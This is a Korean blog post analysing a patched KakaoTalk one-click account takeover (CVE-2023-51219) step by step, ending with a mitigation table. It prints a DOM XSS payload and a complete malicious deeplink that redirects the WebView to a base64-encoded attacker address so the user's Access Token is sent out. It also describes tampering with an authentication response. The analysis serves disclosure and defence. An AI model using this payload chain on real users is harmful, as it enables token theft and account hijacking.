+++
date = '2026-02-25T15:50:55+09:00'
draft = false
title = '[Review] KakaoTalk 1-click account hijacking 분석 (CVE-2023-51219)'
summary = "링크 클릭 한 번이 카카오톡 계정 탈취와 공격자의 PC 등록으로 이어지는 과정을 단계별로 분석"
toc = true
tags = ["KakaoTalk", "XSS", "DOM-Based", "WebView", "Deeplink", "Authentication"]
url = '/review/review-kakaotalk-1-click-account-hijacking-분석-cve-2023-51219/'
+++
---

## 들어가며

PC에 카카오톡을 새로 설치하면 계정과 비밀번호를 입력하고, 휴대폰으로 인증번호까지 확인해야 로그인이 된다.  
번거롭긴 하지만 한 번 등록해 두면 그 뒤로는 휴대폰을 꺼내지 않아도 PC에서 대화를 보고 보낼 수 있다.

그런데 이 등록을 다른 사람이 자기 PC로 해낸다면 이야기가 달라진다.  
카카오톡의 일반 채팅방은 종단간 암호화(E2EE)가 기본으로 적용되어 있지 않아, 내 계정에 등록된 기기라면 그 사람의 PC에서도 내 대화를 읽을 수 있다.

물론 그러려면 내 비밀번호를 알아야 하고, 내 휴대폰으로 확인하는 인증번호까지 통과해야 한다.  
하지만 2023년 12월 카카오에 제보된 CVE-2023-51219에서 피해자가 한 일은 링크를 한 번 누른 것뿐이었다.

> “링크를 한 번 눌렀을 뿐인데, 비밀번호와 인증번호는 어떻게 통과한 걸까?”

이번 글에서는 이 취약점을 찾아 공개한 [stulle123의 분석](https://stulle123.github.io/posts/kakaotalk-account-takeover/)을 따라, 링크 클릭 한 번이 공격자의 PC 등록으로 이어지는 과정을 살펴본다.

---

## 링크를 누르면 열리는 화면

오픈채팅 링크를 누르면 카카오톡 앱이 바로 열리는 것을 본 적이 있을 것이다.  
이렇게 URL로 앱의 특정 화면을 직접 여는 기술을 [딥링크(Deep Link)](https://developer.android.com/training/app-links/create-deeplinks?hl=ko)라고 한다.

이번 공격도 `kakaotalk://buy`로 시작하는 딥링크에서 출발한다. 이 링크를 누르면 카카오톡의 쇼핑 화면인 `CommerceBuyActivity`가 열린다.  
Activity는 안드로이드 앱의 화면 단위이고, [`exported`](https://developer.android.com/privacy-and-security/risks/android-exported?hl=ko) 속성이 켜져 있으면 앱 밖에서도 열 수 있다.

`CommerceBuyActivity`는 앱 안에 웹페이지를 띄우는 [WebView](https://developer.android.com/develop/ui/views/layout/webapps/webview?hl=ko)로 만들어져 있다.  
즉, 링크를 누르면 카카오톡 안에서 `https://buy.kakao.com`이라는 웹페이지가 열리는 것이다.

여기서 한 가지 이상한 점이 있다.  
브라우저로 쇼핑몰에 접속하면 로그인부터 해야 하는데, 앱 안에서 열린 이 페이지는 로그인을 묻지 않아도 내가 누구인지 알고 있다.

이는 웹뷰가 페이지를 요청할 때 HTTP `Authorization` 헤더에 사용자의 Access Token을 함께 보내기 때문이다.  
덕분에 사용자는 다시 로그인하지 않아도 되지만, 반대로 이 토큰을 손에 넣은 사람은 비밀번호 없이도 그 사용자로 요청을 보낼 수 있다.

그렇다면 이 토큰은 카카오 서버로만 보내지는 걸까?  
원문에서는 웹뷰를 개발자 도구로 연 뒤, 콘솔에서 공격자의 서버로 이동시켜 이를 확인한다.

```js
document.location = "http://<공격자 IP>:5555/";
```

다음은 원문에 실린, 공격자의 서버가 받은 요청의 일부이다.

```http
GET /foo.html HTTP/1.1
Host: 192.168.178.20:5555
User-Agent: ...;KAKAOTALK 2610420;KAKAOTALK 10.4.2
authorization: 64f03846070b4a9ea8d8798ce14220ce...
X-Requested-With: com.kakao.talk
```

카카오와 아무 관련이 없는 주소로 이동했는데도 토큰이 그대로 따라왔다.  
즉, 공격자는 토큰을 읽어 내는 코드를 따로 만들 필요도 없이, 이 웹뷰를 자신의 서버로 이동시키기만 하면 된다.

---

## 의문: 공격자의 주소를 바로 넣을 수는 없을까?

그렇다면 딥링크에 공격자의 주소를 넣어서 보내면 끝나는 것 아닌가?  
카카오톡이 딥링크를 웹뷰에서 열 주소로 바꾸는 코드를 보면 그렇게 간단하지는 않다.

```java
// "https://buy.kakao.com"
String m36725d = C24983v.m36725d();

// ... 생략 ...

if (("kakaotalk".equals(uri.getScheme()) || "alphatalk".equals(uri.getScheme())) && "buy".equals(uri.getHost())) {
    if (!TextUtils.isEmpty(uri.getPath())) {
        m36725d = String.format("%s%s", m36725d, uri.getPath());
    }

    if (!TextUtils.isEmpty(uri.getQuery())) {
        m36725d = String.format("%s?%s", m36725d, uri.getQuery());
    }

    // ... 생략 ...
}
```

`https://buy.kakao.com`이 먼저 정해져 있고, 딥링크에서 가져온 경로와 쿼리는 그 뒤에 이어 붙는다.  
딥링크에 공격자의 주소를 넣더라도 다음과 같이 `buy.kakao.com`의 경로로 바뀌어 버린다.

```text
kakaotalk://buy/foo           →  https://buy.kakao.com/foo
kakaotalk://buy/attacker.com  →  https://buy.kakao.com/attacker.com
```

즉, 공격자가 정할 수 있는 것은 도메인 뒤쪽뿐이고, 처음 열리는 페이지는 반드시 `buy.kakao.com`이 된다.

하지만 앱이 정해 주는 것은 어디까지나 처음 여는 주소이다.  
앞에서 콘솔로 이동시켰을 때처럼, 일단 열린 페이지가 다른 곳으로 이동하는 것은 막지 않았고 토큰도 그대로 따라갔다.

따라서 공격자에게 남은 일은 `buy.kakao.com`에서 출발해 자신의 서버까지 이어지는 길을 찾는 것으로 좁혀진다.

---

## buy.kakao.com에서 빠져나가기

`buy.kakao.com`을 살펴보던 원문의 저자는 다음과 같은 주소를 찾아낸다.

```text
https://buy.kakao.com/auth/0/cleanFrontRedirect?returnUrl=<이동할 주소>
```

`returnUrl`에 적힌 주소로 페이지를 이동시켜 주는 기능이다. 로그인을 마친 사용자를 원래 보던 페이지로 돌려보낼 때 흔히 볼 수 있는 방식으로, 이 주소도 비슷한 용도였을 것으로 추측된다.

그렇다면 `returnUrl`에 공격자의 주소를 넣으면 되지 않을까?  
아쉽게도 이 기능은 `kakao.com` 도메인으로만 이동시켜 주었다. 공격자의 서버로 바로 가는 길은 여전히 막혀 있는 것이다.

하지만 갈 수 있는 곳이 `buy.kakao.com` 하나에서 `kakao.com`의 모든 하위 도메인으로 늘어났다.  
앞에서 본 것처럼 웹뷰를 공격자의 서버로 이동시키는 데는 `document.location` 한 줄이면 충분하다. 수많은 하위 도메인 중 한 곳에서라도 공격자가 넣은 자바스크립트가 실행된다면, 나머지 길은 그 스크립트가 열어 줄 수 있다.

---

## XSS 탐색

원문에서는 검색 기능이 있는 하위 도메인을 구글 검색으로 찾는다.

```text
site:*.kakao.com inurl:search
```

그 결과로 나온 주소 중 하나가 다음과 같았다.

```text
https://m.shoppinghow.kakao.com/m/search/q/yyqw6t29
```

`yyqw6t29`는 누가 봐도 상품을 찾으려고 입력한 검색어가 아니다.  
원문의 저자는 이 문자열을 Burp Suite의 [DOM Invader](https://portswigger.net/burp/documentation/desktop/tools/dom-invader/settings/canary)가 사용하는 canary로 보았다. canary는 입력값이 페이지의 어디로 흘러가는지 추적하려고 넣는 임의의 문자열이다. 즉, 누군가 이 검색 페이지를 먼저 테스트한 흔적이 구글에 남아 있던 것이다.

실제로 이 페이지에서 `alert(1)`을 검색하자 경고창이 나타났다. 이미 다른 누군가가 상품 이름에 넣어 둔 것으로 보이는 Stored XSS 페이로드가 검색 결과에 함께 나온 것이었다.

여기서 더 살펴본 끝에, 상품 페이지에서 검색어가 `innerHTML`로 들어가는 곳을 찾았고 다음 페이로드가 실행되었다.

```html
"><img src=x onerror=alert(1);>
```

`<script>` 대신 `<img>`의 `onerror`를 사용한 이유는 [InnerHTML과 Script 태그 분석](/analysis/analysis-innerhtml%EA%B3%BC-script-%ED%83%9C%EA%B7%B8-%EB%B6%84%EC%84%9D/)에서 살펴본 것과 같다. `innerHTML`로 삽입한 `<script>`는 실행되지 않기 때문이다.

### 완성된 딥링크

지금까지 찾은 것을 이어 붙이면 딥링크 하나가 완성된다.

```text
kakaotalk://buy/auth/0/cleanFrontRedirect?returnUrl=https://m.shoppinghow.kakao.com/m/product/Q24620753380/q:"><img src=x onerror="document.location=atob('aHR0cDovLzE5Mi4xNjguMTc4LjIwOjU1NTUv');">
```

`atob()` 안의 문자열은 공격자의 서버 주소인 `http://192.168.178.20:5555/`를 Base64로 인코딩한 것으로, 주소를 그대로 넣었을 때 걸리는 필터를 피하기 위한 것이다.

![딥링크를 누른 뒤 웹뷰가 buy.kakao.com, m.shoppinghow.kakao.com을 거쳐 공격자의 서버로 이동하는 동안 Access Token이 함께 전달되는 과정](images/token-path.svg)

*그림 1. 링크를 누른 뒤 웹뷰가 이동하는 경로.*

피해자가 링크를 누르면 웹뷰는 이 세 곳을 차례로 거치고, 마지막 요청에 실린 Access Token이 공격자의 서버에 도착한다.  
원문은 이 상태에서 `intent://` 스킴을 이용하면 외부에 공개되지 않은 카카오톡의 다른 화면까지 열 수 있다고 덧붙인다.

---

## 새로운 의문: 토큰만으로 PC에 로그인할 수 있을까?

이제 공격자는 피해자의 Access Token을 가지고 있다. 하지만 PC용 카카오톡의 로그인 화면은 토큰이 아니라 비밀번호를 요구한다.

비밀번호를 모르면 재설정하면 된다. 문제는 재설정할 때도 본인인지 확인한다는 것이다.  
보통은 가입할 때 등록한 이메일이나 휴대폰으로 인증번호를 보내므로, 공격자가 받아 볼 수 있는 쪽을 찾아야 한다.

### 카카오 메일

원문에서 먼저 노린 것은 카카오 메일이다.  
메일에 접근하려면 메일용 토큰이 따로 필요한데, 이 토큰을 발급하는 API가 확인하는 것은 앞에서 훔친 Access Token이었다. 토큰 하나로 다른 토큰을 받아 피해자의 메일함을 열 수 있었던 것이다.

피해자가 카카오 메일을 쓰지 않아도 결과는 같다. 훔친 토큰으로 카카오 메일을 새로 만들면, 추가 확인 없이 기존에 등록된 이메일 주소를 덮어쓸 수 있었다.

### 인증번호를 메일로 돌리기

이제 비밀번호 재설정을 진행하면 인증번호는 메일이 아닌 피해자의 휴대폰으로 간다.  
어디로 보낼지는 서버가 정한 것이니 공격자가 바꿀 수 없을 것 같지만, 재설정 페이지가 서버에서 받은 응답을 보면 다음과 같은 값이 있다.

```json
{
  "status": 0,
  "verify_types": [0],
  "two_step_verification": false,
  "account_type": 0
}
```

`verify_types`는 사용할 수 있는 인증 방법의 목록이고, `0`은 이메일을 뜻한다.  
위 응답은 공격자가 Burp Suite로 가로채 `verify_types`를 `0`으로 고친 뒤의 모습이다. 그러자 화면에 이메일로 인증하는 버튼이 나타났고, 인증번호는 공격자가 열어 둔 메일함으로 도착했다.

자기 브라우저가 받은 응답을 고쳤을 뿐인데 서버까지 속은 셈이다.  
서버가 이 계정에 이메일 인증을 허용했는지 다시 확인하지 않고, 화면에서 고른 방법을 그대로 따랐기 때문으로 추측된다.

뒤이어 전화번호를 묻는 단계가 한 번 더 있지만, 여기에 필요한 전화번호도 훔친 토큰으로 조회한 계정 설정에 들어 있었다.  
원문에서는 `/kakao_accounts/check_phone_number.json`으로 보내는 요청의 국가 코드와 전화번호를 고쳐 이 단계를 통과하고, 새 비밀번호를 설정한다.

---

## 또 다른 의문: 휴대폰 인증번호는 어떻게 통과했을까?

새 비밀번호로 PC에 로그인하면 도입에서 본 마지막 관문이 나온다. 숫자 네 자리로 된 PIN이다.

네 자리라면 경우의 수는 1만 개뿐이니 전부 넣어 보면 될 것 같다.  
그러나 다섯 번 틀리면 더 이상 입력할 수 없도록 막혀 있었다.

여기서 이 PIN이 누구에게 전달되는지를 다시 볼 필요가 있다.  
PC에 표시된 번호를 휴대폰의 카카오톡에 입력하거나, 반대로 휴대폰의 카카오톡에 온 번호를 PC에 입력하는 방식이다. 두 경우 모두 휴대폰을 가진 사람만 할 수 있는 일처럼 보인다.

하지만 서버는 휴대폰을 직접 볼 수 없다. 서버에 도착하는 것은 카카오톡 앱이 보낸 요청이고, 그 요청이 누구의 것인지는 `Authorization` 헤더의 Access Token으로 구분한다.  
공격자가 같은 토큰을 붙여 PIN을 조회하는 요청을 보내자, 서버는 다음과 같이 응답하였다.

```json
{"status": 0, "isVerified": true, "passcode": "8825"}
```

PC에 표시된 번호를 승인하는 요청 역시 같은 토큰으로 보낼 수 있었다.

즉, 서버가 피해자의 휴대폰이라고 믿은 것은 휴대폰 안에 있던 토큰이었고, 그 토큰은 링크를 누른 순간 이미 공격자에게 넘어가 있었다.  
이렇게 공격자의 PC가 피해자의 계정에 등록되고, 일반 채팅방의 대화를 읽을 수 있게 된다.

---

## 대응 방안

카카오는 제보를 받은 뒤 `buy.kakao.com`을 내리고 `cleanFrontRedirect`를 제거했으며, 이후 버전에서는 `CommerceBuyActivity`도 삭제하였다.

이 공격은 다섯 단계가 모두 이어져야 성립하므로, 그중 한 곳만 끊겨 있었어도 PC 등록까지는 이어지지 못했을 것이다.

| 단계 | 통과할 수 있었던 이유 | 끊을 수 있는 방법 |
| --- | --- | --- |
| 웹뷰 | 어느 주소로 이동하든 토큰을 붙였다 | 정해진 카카오 도메인으로 보내는 요청에만 토큰을 붙인다 |
| 리다이렉트 | `kakao.com`의 하위 도메인이면 모두 허용했다 | 실제로 돌아가야 하는 주소만 허용한다 |
| XSS | 검색어를 `innerHTML`로 넣었다 | `textContent`를 사용하거나 HTML로 해석되지 않게 처리한다 |
| 비밀번호 재설정 | 화면에서 고른 인증 방법을 그대로 따랐다 | 허용한 인증 방법을 서버에 저장해 두고 비교한다 |
| PC 등록 | 토큰만으로 PIN을 조회하고 승인할 수 있었다 | 등록된 기기에서 보낸 요청인지 추가로 확인한다 |

---

## 마치며

링크를 한 번 눌렀을 뿐인데 비밀번호와 인증번호까지 통과한 것처럼 보였지만, 두 가지가 따로따로 뚫린 것은 아니었다.  
비밀번호는 메일을 열어 재설정했고 인증번호는 앱인 척 조회했는데, 두 곳에서 모두 피해자 본인이라는 증거로 쓰인 것은 웹뷰가 흘린 Access Token 하나였다.

비밀번호, 이메일, 휴대폰으로 확인 절차를 여러 겹 두더라도, 같은 토큰 하나로 모두 지나갈 수 있다면 실제로는 한 번만 확인하는 것과 크게 다르지 않다고 생각한다.

이는 취약점을 분석하는 입장에서도 마찬가지이다. 토큰이 유출되는 것을 확인했다면 거기서 멈추지 않고 그 토큰을 본인이라는 증거로 받아 주는 곳이 어디까지인지 따라가 봐야, 링크 클릭 한 번의 영향이 어디까지 미치는지 드러날 것이다.

---

> 참고자료  
> https://stulle123.github.io/posts/kakaotalk-account-takeover/  
> https://developer.android.com/training/app-links/create-deeplinks?hl=ko  
> https://developer.android.com/privacy-and-security/risks/android-exported?hl=ko  
> https://developer.android.com/develop/ui/views/layout/webapps/webview?hl=ko  
> https://portswigger.net/burp/documentation/desktop/tools/dom-invader/settings/canary  
